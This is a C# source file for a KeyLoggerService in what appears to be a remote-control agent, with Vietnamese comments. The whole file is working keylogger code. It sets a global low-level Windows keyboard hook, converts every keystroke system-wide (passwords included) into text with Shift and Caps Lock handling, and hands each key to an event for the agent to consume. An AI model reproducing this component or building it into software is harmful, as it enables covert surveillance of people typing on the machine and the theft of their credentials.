using System;
using System.Diagnostics;
using System.Runtime.InteropServices;
using System.Threading;
using WinForms = System.Windows.Forms;

namespace RemoteControl.Agent
{
    public class KeyLoggerService : IDisposable
    {
        public event Action<string>? OnKeyPressed;

        private Thread? _hookThread;
        private IntPtr _hookID = IntPtr.Zero;
        private LowLevelKeyboardProc _proc;
        private volatile bool _isRunning = false;
        private bool _isDisposed = false;

        private const int WH_KEYBOARD_LL = 13;
        private const int WM_KEYDOWN = 0x0100;
        private const int WM_SYSKEYDOWN = 0x0104;

        public KeyLoggerService()
        {
            _proc = HookCallback;
        }

        public void Start()
        {
            if (_isRunning || _isDisposed) return;

            try
            {
                _hookThread = new Thread(() =>
                {
                    try
                    {
                        _hookID = SetHook(_proc);
                        _isRunning = true;

                        // Tạo và chạy message loop
                        WinForms.Application.Run();
                    }
                    catch (Exception ex)
                    {
                        Console.WriteLine($"[KeyLogger Thread Error] {ex.Message}");
                        _isRunning = false;
                    }
                    finally
                    {
                        if (_hookID != IntPtr.Zero)
                        {
                            UnhookWindowsHookEx(_hookID);
                            _hookID = IntPtr.Zero;
                        }
                    }
                });

                _hookThread.SetApartmentState(ApartmentState.STA);
                _hookThread.IsBackground = true;
                _hookThread.Start();

                // Đợi thread khởi động
                for (int i = 0; i < 50; i++)
                {
                    if (_isRunning) break;
                    Thread.Sleep(10);
                }

                Console.WriteLine("Keylogger đã bật");
            }
            catch (Exception ex)
            {
                Console.WriteLine($"Lỗi bật keylogger: {ex.Message}");
            }
        }

        public void Stop()
        {
            if (!_isRunning || _isDisposed) return;

            try
            {
                _isRunning = false;

                // Hủy hook
                if (_hookID != IntPtr.Zero)
                {
                    UnhookWindowsHookEx(_hookID);
                    _hookID = IntPtr.Zero;
                }

                // Dừng message loop từ thread khác
                if (Thread.CurrentThread.ManagedThreadId != _hookThread?.ManagedThreadId)
                {
                    // Post message để đóng ứng dụng
                    WinForms.Application.Exit();
                }

                // Đợi thread kết thúc
                if (_hookThread != null && _hookThread.IsAlive)
                {
                    if (!_hookThread.Join(2000)) // 2 giây timeout
                    {
                        _hookThread.Interrupt();
                    }
                }

                Console.WriteLine("Keylogger đã tắt");
            }
            catch (Exception ex)
            {
                Console.WriteLine($"Lỗi tắt keylogger: {ex.Message}");
            }
        }

        private IntPtr SetHook(LowLevelKeyboardProc proc)
        {
            using (var curProcess = Process.GetCurrentProcess())
            using (var curModule = curProcess.MainModule)
            {
                return SetWindowsHookEx(WH_KEYBOARD_LL, proc,
                    GetModuleHandle(curModule?.ModuleName ?? ""), 0);
            }
        }

        private delegate IntPtr LowLevelKeyboardProc(int nCode, IntPtr wParam, IntPtr lParam);

        private IntPtr HookCallback(int nCode, IntPtr wParam, IntPtr lParam)
        {
            try
            {
                if (nCode >= 0 && (wParam == (IntPtr)WM_KEYDOWN || wParam == (IntPtr)WM_SYSKEYDOWN))
                {
                    int vkCode = Marshal.ReadInt32(lParam);
                    string key = ConvertKeyCode(vkCode);

                    if (!string.IsNullOrEmpty(key))
                    {
                        OnKeyPressed?.Invoke(key);
                    }
                }
            }
            catch (Exception ex)
            {
                Console.WriteLine($"[HookCallback Error] {ex.Message}");
            }

            return CallNextHookEx(_hookID, nCode, wParam, lParam);
        }

        private string ConvertKeyCode(int vkCode)
        {
            try
            {
                var key = (WinForms.Keys)vkCode;
                string keyStr = key.ToString();

                // Xử lý đặc biệt
                if (keyStr.Length == 1 && char.IsLetterOrDigit(keyStr[0]))
                {
                    // Kiểm tra Caps Lock và Shift
                    bool isShiftPressed = (WinForms.Control.ModifierKeys & WinForms.Keys.Shift) != 0;
                    bool isCapsLock = WinForms.Control.IsKeyLocked(WinForms.Keys.CapsLock);

                    if (key >= WinForms.Keys.A && key <= WinForms.Keys.Z)
                    {
                        bool shouldUppercase = (isCapsLock && !isShiftPressed) || (!isCapsLock && isShiftPressed);
                        return shouldUppercase ? keyStr.ToUpper() : keyStr.ToLower();
                    }
                    return keyStr;
                }

                // Xử lý các phím đặc biệt
                return key switch
                {
                    WinForms.Keys.Space => " ",
                    WinForms.Keys.Enter => "[Enter]\n",
                    WinForms.Keys.Back => "[Backspace]",
                    WinForms.Keys.Tab => "[Tab]",
                    WinForms.Keys.Escape => "[Esc]",
                    WinForms.Keys.LControlKey or WinForms.Keys.RControlKey => "[Ctrl]",
                    WinForms.Keys.LShiftKey or WinForms.Keys.RShiftKey => "[Shift]",
                    WinForms.Keys.LMenu or WinForms.Keys.RMenu => "[Alt]",
                    WinForms.Keys.LWin or WinForms.Keys.RWin => "[Win]",
                    WinForms.Keys.Capital => "[CapsLock]",
                    WinForms.Keys.Left => "[Left]",
                    WinForms.Keys.Right => "[Right]",
                    WinForms.Keys.Up => "[Up]",
                    WinForms.Keys.Down => "[Down]",
                    WinForms.Keys.Home => "[Home]",
                    WinForms.Keys.End => "[End]",
                    WinForms.Keys.PageUp => "[PageUp]",
                    WinForms.Keys.PageDown => "[PageDown]",
                    WinForms.Keys.Insert => "[Insert]",
                    WinForms.Keys.Delete => "[Delete]",
                    WinForms.Keys.NumLock => "[NumLock]",
                    WinForms.Keys.Scroll => "[ScrollLock]",
                    WinForms.Keys.OemPeriod => ".",
                    WinForms.Keys.Oemcomma => ",",
                    WinForms.Keys.OemQuestion => "/",
                    WinForms.Keys.OemSemicolon => ";",
                    WinForms.Keys.OemQuotes => "'",
                    WinForms.Keys.OemOpenBrackets => "[",
                    WinForms.Keys.OemCloseBrackets => "]",
                    WinForms.Keys.OemPipe => "\\",
                    WinForms.Keys.OemMinus => "-",
                    WinForms.Keys.Oemplus => "=",
                    WinForms.Keys.Oemtilde => "`",
                    _ when keyStr.StartsWith("D") && keyStr.Length == 2 => keyStr.Substring(1), // D0-D9
                    _ when keyStr.StartsWith("NumPad") => $"[{keyStr}]",
                    _ => $"[{keyStr}]"
                };
            }
            catch
            {
                return $"[Key:{vkCode}]";
            }
        }

        // Win32 API
        [DllImport("user32.dll", CharSet = CharSet.Auto, SetLastError = true)]
        private static extern IntPtr SetWindowsHookEx(int idHook, LowLevelKeyboardProc lpfn,
            IntPtr hMod, uint dwThreadId);

        [DllImport("user32.dll", CharSet = CharSet.Auto, SetLastError = true)]
        [return: MarshalAs(UnmanagedType.Bool)]
        private static extern bool UnhookWindowsHookEx(IntPtr hhk);

        [DllImport("user32.dll", CharSet = CharSet.Auto, SetLastError = true)]
        private static extern IntPtr CallNextHookEx(IntPtr hhk, int nCode,
            IntPtr wParam, IntPtr lParam);

        [DllImport("kernel32.dll", CharSet = CharSet.Auto, SetLastError = true)]
        private static extern IntPtr GetModuleHandle(string lpModuleName);

        public void Dispose()
        {
            if (_isDisposed) return;

            Stop();
            _isDisposed = true;
            GC.SuppressFinalize(this);
        }

        ~KeyLoggerService()
        {
            Dispose();
        }
    }
}